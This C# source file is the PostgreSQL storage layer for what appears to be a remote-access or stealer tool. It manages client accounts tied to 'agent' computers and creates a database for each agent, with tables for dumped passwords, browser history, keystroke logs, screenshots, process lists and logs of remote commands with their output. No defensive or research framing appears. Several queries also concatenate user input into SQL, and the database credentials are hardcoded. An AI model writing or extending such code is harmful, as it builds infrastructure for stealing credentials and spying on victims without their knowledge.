using Npgsql;
using Serialize_Protobuf_Management;
using System;
using System.Data;
using System.Transactions;
using static System.Runtime.InteropServices.JavaScript.JSType;

namespace PostgresUsageClass
{
    public static class ManagementDatabaseUsage
    {

        public static PostgresUsage SetupConnection()
        {
            try
            {
                return new PostgresUsage("Host=localhost;Username=postgres;Password=postgres;Database=management");
            }
            catch (Exception ex)
            {
                Console.WriteLine(ex.ToString());
                return null;
            }
        }

        public static void SetupConnection(PostgresUsage postgres)
        {
            try
            {
                postgres = new PostgresUsage("Host=localhost;Username=postgres;Password=postgres;Database=management");
            }
            catch (Exception ex)
            {
                Console.WriteLine(ex.ToString());
            }
        }
        public static void CreateNewUser(PostgresUsage postgres, string username, string password)
        {
            try
            {
                NpgsqlCommand cmd = postgres.GetCmdObject();
                cmd.Parameters.Clear();
                cmd.CommandText = "INSERT INTO login(username, password) VALUES(@username, @password);";
                cmd.Parameters.AddWithValue("username", username);
                cmd.Parameters.AddWithValue("password", password);
                cmd.ExecuteNonQuery();
            }
            catch (Exception ex)
            {
                Console.WriteLine("There's a problem in user creation :\n" + ex.ToString());
            }
        }
        public static void DeleteUser(PostgresUsage postgres, string username)
        {
            Console.WriteLine("Deleting user: " + username);
            try
            {
                string client_id = GetClientIDByUsername(postgres, username);
                var reader = postgres.GetOutputFromExecution("SELECT computer_id FROM connected_computer WHERE client_id = '" + client_id + "';");
                List<string> DatabaseNames = new List<string>();
                if (reader.HasRows)
                {
                    DatabaseNames.Add(reader.GetValue(0).ToString());
                    while (reader.Read())
                    {
                        DatabaseNames.Add(reader.GetValue(0).ToString());
                    }
                }
                reader.Close();

                foreach (string dbName in DatabaseNames)
                {
                    Console.WriteLine("deleting Agent Database: d" + dbName);
                    postgres.ExecuteWithOutOutput("DROP DATABASE IF EXISTS d" + dbName + ";");
                }
                postgres.ExecuteWithOutOutput("DELETE FROM connected_computer WHERE client_id = (SELECT client_id FROM login WHERE username = '" + username + "');");
                NpgsqlCommand cmd = postgres.GetCmdObject();
                cmd.Parameters.Clear();
                cmd.CommandText = "DELETE FROM login WHERE username = @username;";
                cmd.Parameters.AddWithValue("username", username);
                cmd.ExecuteNonQuery();
            }
            catch (Exception ex)
            {
                Console.WriteLine("There's a problem in user deletion :\n" + ex.ToString());
            }
        }

        public static string GetClientIDByUsername(PostgresUsage postgres, string userName)
        {
            var reader = postgres.GetOutputFromExecution("SELECT client_id FROM login WHERE username = '" + userName + "';");
            string res = reader.GetValue(0).ToString();
            Console.WriteLine("Client ID for user " + userName + " is: " + res);
            reader.Close();
            return res;
        }

        public static void ConnectClientwithComputer(PostgresUsage postgres, string userName, string computerID)
        {
            string clientID = GetClientIDByUsername(postgres, userName);
            postgres.ExecuteWithOutOutput("INSERT INTO connected_computer(client_id, computer_id) VALUES('" + clientID + "', '" + computerID + "');");
        }
    }

    public static class AgentDatabaseUsage
    {
        public static void InsertCurrentWorkingProcesses(PostgresUsage postgres, List<string> ProcessNames, List<long> ProcessWorkingTime)
        {
            try
            {
                using (var transaction = postgres.GetConnection().BeginTransaction())
                {
                    using (var cmd = postgres.CreateCommand())
                    {
                        cmd.CommandText = "TRUNCATE TABLE system_info";
                        cmd.ExecuteNonQuery();
                        cmd.Transaction = transaction;

                        cmd.Parameters.Clear();
                        cmd.CommandText = "INSERT INTO system_info(process_name, working_time) VALUES(@processname, @workingtime)";
                        cmd.Parameters.Add("processname", NpgsqlTypes.NpgsqlDbType.Varchar);
                        cmd.Parameters.Add("workingtime", NpgsqlTypes.NpgsqlDbType.Bigint);

                        int cnt = 0;
                        foreach (var processName in ProcessNames)
                        {

                            try
                            {
                                cmd.Parameters["processname"].Value = processName;
                                cmd.Parameters["workingtime"].Value = ProcessWorkingTime.ToArray()[cnt];
                                cmd.ExecuteNonQuery();
                            }
                            catch (Exception ex)
                            {
                                Console.WriteLine("Theres a problem with inserting one of the infos of the working process " + ex.ToString());
                            }
                            cnt++;
                        }
                        transaction.Commit();
                    }
                }
            }
            catch (Exception ex)
            {
                Console.WriteLine("Theres a problem with inserting the Current Working Processes " + ex.ToString());
            }
        }
        public static void InsertPasswordDump(PostgresUsage postgres, string[] Strings)
        {
            try
            {
                using (var transaction = postgres.GetConnection().BeginTransaction())
                {
                    using (var cmd = postgres.CreateCommand())
                    {
                        cmd.Transaction = transaction;

                        cmd.CommandText = "INSERT INTO password_dump(site, username, password) VALUES(@url, @username, @password)";
                        cmd.Parameters.Add("url", NpgsqlTypes.NpgsqlDbType.Varchar);
                        cmd.Parameters.Add("username", NpgsqlTypes.NpgsqlDbType.Varchar);
                        cmd.Parameters.Add("password", NpgsqlTypes.NpgsqlDbType.Varchar);




                        foreach (string str in Strings)
                        {
                            try
                            {
                                string[] split = str.Split(" ");
                                string url = split[0], email = split[1], password = split[2];
                                Console.WriteLine("url : " + url + " email : " + email + " password : " + password);
                                cmd.Parameters["url"].Value = url;
                                cmd.Parameters["username"].Value = email;
                                cmd.Parameters["password"].Value = password;
                                cmd.ExecuteNonQuery();
                            }
                            catch (Exception ex)
                            {
                                Console.WriteLine("Theres a problem with inserting one of the passwords : " + ex.ToString());
                            }
                        }
                        transaction.Commit();
                    }
                }
            }
            catch (Exception ex)
            {
                Console.WriteLine("Theres a problem in Password Inserting");
            }
        }
        public static void InsertHistoryBatch(PostgresUsage postgres, string condition, string browser, string profile, List<(string url, DateTime visitTime)> entries)
        {
            if (entries == null || entries.Count == 0)
            {
                Console.WriteLine("No history entries to insert");
                return;
            }

            try
            {
                using (var transaction = postgres.GetConnection().BeginTransaction())
                {
                    using (var cmd = postgres.CreateCommand())
                    {
                        cmd.Transaction = transaction;

                        cmd.CommandText = @"INSERT INTO history_dump(condition, site, browser, profile, visit_time) 
                               VALUES(@condition, @site, @browser, @profile, @visit_time)";

                        // Prepare parameters once
                        cmd.Parameters.Add("condition", NpgsqlTypes.NpgsqlDbType.Varchar);
                        cmd.Parameters.Add("site", NpgsqlTypes.NpgsqlDbType.Varchar);
                        cmd.Parameters.Add("browser", NpgsqlTypes.NpgsqlDbType.Varchar);
                        cmd.Parameters.Add("profile", NpgsqlTypes.NpgsqlDbType.Varchar);
                        cmd.Parameters.Add("visit_time", NpgsqlTypes.NpgsqlDbType.Timestamp);
                        int inserted = 0;
                        int errors = 0;
                        
                        foreach (var (url, visitTime) in entries)
                        {
                            try
                            {
                                // Condition can be NULL
                                cmd.Parameters["condition"].Value = string.IsNullOrWhiteSpace(condition)
                                    ? (object)DBNull.Value
                                    : condition;

                                cmd.Parameters["site"].Value = string.IsNullOrWhiteSpace(url)
                                    ? "unknown"
                                    : (url.Length > 32779 ? url.Substring(0, 32779) : url);

                                cmd.Parameters["browser"].Value = string.IsNullOrWhiteSpace(browser)
                                    ? "unknown"
                                    : (browser.Length > 20 ? browser.Substring(0, 20) : browser);

                                cmd.Parameters["profile"].Value = string.IsNullOrWhiteSpace(profile)
                                    ? "default"
                                    : (profile.Length > 30 ? profile.Substring(0, 30) : profile);

                                cmd.Parameters["visit_time"].Value = visitTime.ToLocalTime();

                                cmd.ExecuteNonQuery();
                                inserted++;

                                if (inserted % 1000 == 0)
                                {
                                    Console.WriteLine($"Progress: {inserted}/{entries.Count} entries inserted...");
                                }
                            }
                            catch (Exception ex1)
                            {
                                errors++;
                                if (errors <= 5)
                                {
                                    Console.WriteLine($" Error inserting entry #{inserted + errors}: {ex1.Message}");
                                    Console.WriteLine($"   URL: {url ?? "NULL"}");
                                    Console.WriteLine($"   Browser: {browser ?? "NULL"}");
                                    Console.WriteLine($"   Profile: {profile ?? "NULL"}");
                                }
                            }
                        }

                        transaction.Commit();
                        Console.WriteLine($"Inserted {inserted}/{entries.Count} history entries" +
                                        (errors > 0 ? $" ({errors} errors)" : ""));
                    }
                }
            }
            catch (Exception ex)
            {
                Console.WriteLine($"Error in batch insert: {ex.Message}");
            }
        }

        public static void ClearCommandOutputLog(PostgresUsage postgres)
        {
            try
            {
                NpgsqlCommand cmd = postgres.GetCmdObject();
                cmd.CommandText = "TRUNCATE TABLE command_output_log";
                cmd.ExecuteNonQuery();
            }
            catch (Exception ex)
            {
                Console.WriteLine("Theres a error in clearing command output log : " + ex.Message);
            }
        }
        public static void InsertCommandOutputToLog(PostgresUsage postgres, int id, string commandOutput)
        {
            try
            {
                NpgsqlCommand cmd = postgres.GetCmdObject();
                cmd.Parameters.Clear();
                cmd.CommandText = "UPDATE command_output_log SET output = @output WHERE id = @id";
                cmd.Parameters.AddWithValue("id", id);
                cmd.Parameters.AddWithValue("output", commandOutput);
                cmd.ExecuteNonQuery();
            }
            catch (Exception ex)
            {
                Console.WriteLine("Theres a error in adding command output to table : " + ex.Message);
            }
        }
        public static void InsertCommandToLog(PostgresUsage postgres, int id, string command)
        {
            try
            {
                NpgsqlCommand cmd = postgres.GetCmdObject();
                cmd.Parameters.Clear();
                cmd.CommandText = "INSERT INTO command_output_log(id,command) VALUES(@id,@command)";
                cmd.Parameters.AddWithValue("id", id);
                cmd.Parameters.AddWithValue("command", command);
                cmd.ExecuteNonQuery();
            }
            catch (Exception ex)
            {
                Console.WriteLine($"Parameters: id {id}, command, {command}");
                Console.WriteLine("Theres a error in adding command to table : " + ex.Message);
            }
        }
        public static void InsertScreenShot(PostgresUsage postgres, string condition, byte[] screenshot)
        {
            try
            {
                NpgsqlCommand cmd = postgres.GetCmdObject();
                cmd.Parameters.Clear();
                cmd.CommandText = "INSERT INTO screenshots(condition,file) VALUES(@condition,@screenshot)";
                cmd.Parameters.AddWithValue("condition", condition);
                cmd.Parameters.AddWithValue("screenshot", screenshot);
                cmd.ExecuteNonQuery();
            }
            catch (Exception ex)
            {
                Console.WriteLine("Theres an error in Inserting Screenshot: " + ex.ToString());
            }
        }

        public static void InsertKeyLogInterval(PostgresUsage postgres, string condition, string Interval)
        {
            try
            {
                NpgsqlCommand cmd = postgres.GetCmdObject();
                cmd.Parameters.Clear();
                cmd.CommandText = "INSERT INTO keylog(condition,key_interval) VALUES(@condition,@interval)";
                cmd.Parameters.AddWithValue("condition", condition);
                cmd.Parameters.AddWithValue("interval", Interval);
                cmd.ExecuteNonQuery();
            }
            catch (Exception ex)
            {
                Console.WriteLine("Theres an error in Inserting Screenshot: " + ex.ToString());
            }
        }

        public static string GetLastRule(PostgresUsage postgres)
        {
            string rules = "";
            try
            {
                var reader = postgres.GetOutputFromExecution("SELECT rules FROM rules ORDER BY received_time DESC LIMIT 1;");
                if (reader.HasRows)
                {
                    rules = reader.GetValue(0).ToString();
                }
                else
                {
                    Console.WriteLine("No rules found.");
                }
                reader.Close();
            }
            catch (Exception ex)
            {
                Console.WriteLine("There's a problem in rules reading :\n" + ex.ToString());
            }
            return rules;
        }

        public static void DeleteMessage(PostgresUsage postgres, string message)
        {
            Console.WriteLine("Deleting message: " + message);
            try
            {
                NpgsqlCommand cmd = postgres.GetCmdObject();
                cmd.Parameters.Clear();
                cmd.CommandText = "DELETE FROM messages WHERE message = @msg;";
                cmd.Parameters.AddWithValue("msg", message);
                cmd.ExecuteNonQuery();
            }
            catch (Exception ex)
            {
                Console.WriteLine("There's a problem in message deletion :\n" + ex.ToString());
            }
        }
        public static void InsertMessage(PostgresUsage postgres, string message)
        {
            try
            {
                NpgsqlCommand cmd = postgres.GetCmdObject();
                cmd.Parameters.Clear();
                cmd.CommandText = "INSERT INTO messages(message) VALUES(@msg)";
                cmd.Parameters.AddWithValue("msg", message);
                cmd.ExecuteNonQuery();
            }
            catch (Exception ex)
            {
                Console.WriteLine("There's a problem in message insertion :\n" + ex.ToString());
            }
        }

        public static void InsertMessage(PostgresUsage postgres, string condition, string message)
        {
            try
            {
                NpgsqlCommand cmd = postgres.GetCmdObject();
                cmd.Parameters.Clear();
                cmd.CommandText = "INSERT INTO messages(condition,message) VALUES(@conditon,@msg)";
                cmd.Parameters.AddWithValue("msg", message);
                cmd.Parameters.AddWithValue("conditon", condition);
                cmd.ExecuteNonQuery();
            }
            catch (Exception ex)
            {
                Console.WriteLine("There's a problem in message insertion :\n" + ex.ToString());
            }
        }

        public static void PrintAllMessages(PostgresUsage postgres)
        {
            try
            {
                var reader = postgres.GetOutputFromExecution("SELECT message FROM messages;");
                if (reader.HasRows)
                {
                    Console.WriteLine(reader.GetValue(0));
                    while (reader.Read())
                    {
                        Console.WriteLine(reader.GetValue(0));
                    }
                }
                else
                {
                    Console.WriteLine("No messages found.");
                }
                reader.Close();
            }
            catch (Exception ex)
            {
                Console.WriteLine("There's a problem in message reading :\n" + ex.ToString());
            }
        }

        private static void CreateAgentDatabase(PostgresUsage postgres)
        {
            Console.WriteLine("Creating tables for new Agent Database...");
            postgres.ExecuteWithOutOutput("CREATE TABLE messages (" +
                                          "id BIGSERIAL UNIQUE NOT NULL PRIMARY KEY," +
                                          "condition VARCHAR(50)," +
                                          "received_time timestamp default current_timestamp," +
                                          "message TEXT NOT NULL" +
                                          ");");
            postgres.ExecuteWithOutOutput("CREATE TABLE history_dump (" +
                                          "id BIGSERIAL UNIQUE NOT NULL PRIMARY KEY," +
                                          "condition VARCHAR(50)," +
                                          "site VARCHAR(32779) NOT NULL," +
                                          "browser VARCHAR(20) NOT NULL," +
                                          "profile VARCHAR(30) NOT NULL," +
                                          "visit_time timestamp" +
                                          ");");
            postgres.ExecuteWithOutOutput("CREATE TABLE screenshots (" +
                                          "id BIGSERIAL UNIQUE NOT NULL PRIMARY KEY," +
                                          "condition VARCHAR(50)," +
                                          "received_time timestamp default current_timestamp," +
                                          "file BYTEA NOT NULL" +
                                          ");");
            postgres.ExecuteWithOutOutput("CREATE TABLE rules (" +
                                          "id BIGSERIAL UNIQUE NOT NULL PRIMARY KEY," +
                                          "rules TEXT NOT NULL," +
                                          "received_time timestamp default current_timestamp" +
                                          ");");
            postgres.ExecuteWithOutOutput("CREATE TABLE keylog (" +
                                          "id BIGSERIAL UNIQUE NOT NULL PRIMARY KEY," +
                                          "condition VARCHAR(50)," +
                                          "received_time timestamp default current_timestamp," +
                                          "key_interval TEXT NOT NULL" +
                                          ");");
            postgres.ExecuteWithOutOutput("CREATE TABLE password_dump (" +
                                          "id BIGSERIAL UNIQUE NOT NULL PRIMARY KEY," +
                                          "site VARCHAR(50) NOT NULL," +
                                          "username VARCHAR(30) NOT NULL," +
                                          "password VARCHAR(30) NOT NULL" +
                                          ");");
            postgres.ExecuteWithOutOutput("CREATE TABLE system_info (" +
                                          "id BIGSERIAL UNIQUE NOT NULL PRIMARY KEY," +
                                          "process_name VARCHAR(100) NOT NULL," +
                                          "working_time BIGINT NOT NULL," +
                                          "hostname VARCHAR(40)" +
                                          ");");
            postgres.ExecuteWithOutOutput("CREATE TABLE command_output_log (" +
                                          "id BIGSERIAL NOT NULL UNIQUE," +
                                          "command TEXT NOT NULL," +
                                          "output TEXT" +
                                          ");");
        }
        public static PostgresUsage SetupConnection(string database)
        {
            try
            {
                PostgresUsage postgres = new PostgresUsage($"Host=localhost;Username=postgres;Password=postgres;Database=d{database}");
                return postgres;
            }
            catch (Exception ex)
            {
                if (ex.HResult == -2147467259)
                {
                    Console.WriteLine("No data base Exist");
                    Console.WriteLine("Trying to create new Database for that Agent");
                    PostgresUsage postgres = null;
                    try
                    {
                        postgres = ManagementDatabaseUsage.SetupConnection();
                        postgres.ExecuteWithOutOutput($"CREATE DATABASE d{database};");
                        postgres.CloseAll();
                        postgres.Reconnect($"Host=localhost;Username=postgres;Password=postgres;Database=d{database}");

                    }
                    catch (Exception exFatal)
                    {
                        if (ex.HResult == -2147467259)
                        {
                            Console.WriteLine("Fatal error, There's no management database");
                            postgres.CloseAll();
                            return null;
                        }
                        else
                        {
                            Console.WriteLine(exFatal.ToString());
                            postgres.CloseAll();
                            return null;
                        }
                    }
                    if (postgres != null)
                    {
                        try
                        {
                            CreateAgentDatabase(postgres);
                            return postgres;
                        }
                        catch (Exception exFatal)
                        {
                            Console.WriteLine(exFatal);
                            postgres.CloseAll();
                            return null;
                        }
                    }
                }
            }
            return null;
        }
    }


    public class PostgresUsage
    {
        private NpgsqlConnection conn;
        private NpgsqlCommand cmd = new NpgsqlCommand();
        private NpgsqlDataReader dataReader;
        public PostgresUsage(string connStr)
        {
            conn = new NpgsqlConnection(connStr);
            SetupCmdAndOpenConn();
        }

        public PostgresUsage(NpgsqlConnection conn)
        {
            this.conn = conn;
            SetupCmdAndOpenConn();
        }

        public void Reconnect(string connStr)
        {
            conn = new NpgsqlConnection(connStr);
            SetupCmdAndOpenConn();
        }
        public NpgsqlConnection GetConnection()
        {
            return conn;
        }
        private void SetupCmdAndOpenConn()
        {
            conn.Open();
            cmd.CommandType = CommandType.Text;
            cmd.Connection = conn;
        }
        public NpgsqlCommand GetCmdObject()
        {
            return cmd;
        }

        public NpgsqlCommand CreateCommand()
        {
            var newCmd = new NpgsqlCommand();
            newCmd.Connection = conn;
            newCmd.CommandType = CommandType.Text;
            return newCmd;
        }

        public NpgsqlDataReader GetOutputFromExecution(string SQLCommand)
        {
            cmd.CommandText = SQLCommand;
            dataReader = cmd.ExecuteReader();
            dataReader.Read();
            return dataReader;
        }
        public void ExecuteWithOutOutput(string SQLCommand)
        {
            cmd.CommandText = SQLCommand;
            cmd.ExecuteNonQuery();
        }
        public void CloseAll()
        {
            if (dataReader != null)
            {
                dataReader.Close();
            }
            conn.Close();
        }
    }
}
